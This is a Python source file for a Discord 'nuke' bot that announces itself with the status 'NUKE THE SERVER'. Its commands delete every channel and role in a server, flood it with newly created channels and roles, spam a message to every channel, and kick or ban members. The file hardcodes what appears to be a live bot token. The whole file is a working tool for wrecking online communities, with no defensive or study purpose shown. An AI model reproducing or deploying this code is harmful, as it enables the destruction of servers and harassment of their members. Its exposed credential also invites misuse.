import discord as d
from discord.ext import commands
from discord.ext.commands import bot
import os
import random

TOKEN = 'ODY2OTczMDc4MDcxMDE3NDky.YPaVmQ.mHM2IMcu49psmz0GhZQZ6zYuaIM'
client = commands.Bot(command_prefix='.')


@client.event
async def on_ready():
    game = d.Game('NUKE THE SERVER')
    print('Ready to nuke')
    await client.change_presence(status=d.Status.dnd, activity=game)


def delete_all_channels():
    @client.command()
    async def nuke(ctx):
        await ctx.channel.purge(limit=1)
        for channel in list(client.get_all_channels()):
            await channel.delete()
        new_channel = 'server nuked'
        await ctx.guild.create_text_channel(name=new_channel)
        print('Server nuked')
        for role in list(ctx.guild.roles):
            try:
                await role.delete()
                print(f'{role} has been deleted')
            except:
                continue


def spam_new_channels():
    @client.command()
    async def create(ctx, channelName, amount=1):
        await ctx.channel.purge(limit=1)
        for new_channel in range(0, int(amount)):
            await ctx.guild.create_text_channel(name=channelName)
            print(f'{channelName} was created')
        for reps in range(1, int(amount) + 1):
            await ctx.guild.create_role(name=channelName)
            print(f'{channelName} has been created')

    @create.error
    async def create_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send('Pls mention all of the required arguments')


def spam_messages():
    @client.command()
    async def spam(ctx, message, amount=1):
        counter = 0
        await ctx.channel.purge(limit=1)
        while counter < amount:
            for channel in list(client.get_all_channels()):
                await channel.send(message)
                print(f'Sent {message} at the channel: {channel}')
            counter += 1

    @spam.error
    async def spam_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send('Pls insert the message you want to spam')


def delete_all_roles():
    @client.command(alieses=['dRoles'])
    async def droles(ctx):
        for role in list(ctx.guild.roles):
            try:
                await role.delete()
                print(f'{role} has been deleted')
            except:
                continue


def create_roles():
    @client.command(alieses=["cRoles"])
    async def croles(ctx, new_role_name, amount):
        for reps in range(1, int(amount) + 1):
            await ctx.guild.create_role(name=new_role_name)
            print(f'{new_role_name} has been created')

    @croles.error
    async def croles_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send("Pls specify the name of the new role and the amount of the roles")


def kick_user():
    @client.command(aliases=['Kick', 'KICK', 'kic', 'Kic', ' kick', ' KICK', ' kic', ' Kic'])
    async def kick(ctx, member: d.Member, *, reason=None):
        kick_mbed = d.Embed(
            title='Success',
            description=f'{member} was kicked from the server')
        await member.kick(reason=reason)
        await ctx.send(embed=kick_mbed)

    @kick.error
    async def kick_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send('Please mention a valid user')


def ban_user():
    @client.command(aliases=['Ban', 'BAN', ' Ban', ' ban', ' BAN'])
    async def ban(ctx, member: d.Member, *, reason=None):
        ban_mbed = d.Embed(
            title='Success',
            description=f'{member} was banned from the server')
        await member.ban(reason=reason)
        await ctx.send(embed=ban_mbed)

    @ban.error
    async def ban_error(ctx, error):
        if isinstance(error, d.ext.commands.MissingRequiredArgument):
            await ctx.send('Please mention a valid user')


spam_new_channels()
delete_all_channels()
spam_messages()
delete_all_roles()
create_roles()
kick_user()
ban_user()
client.run(TOKEN)
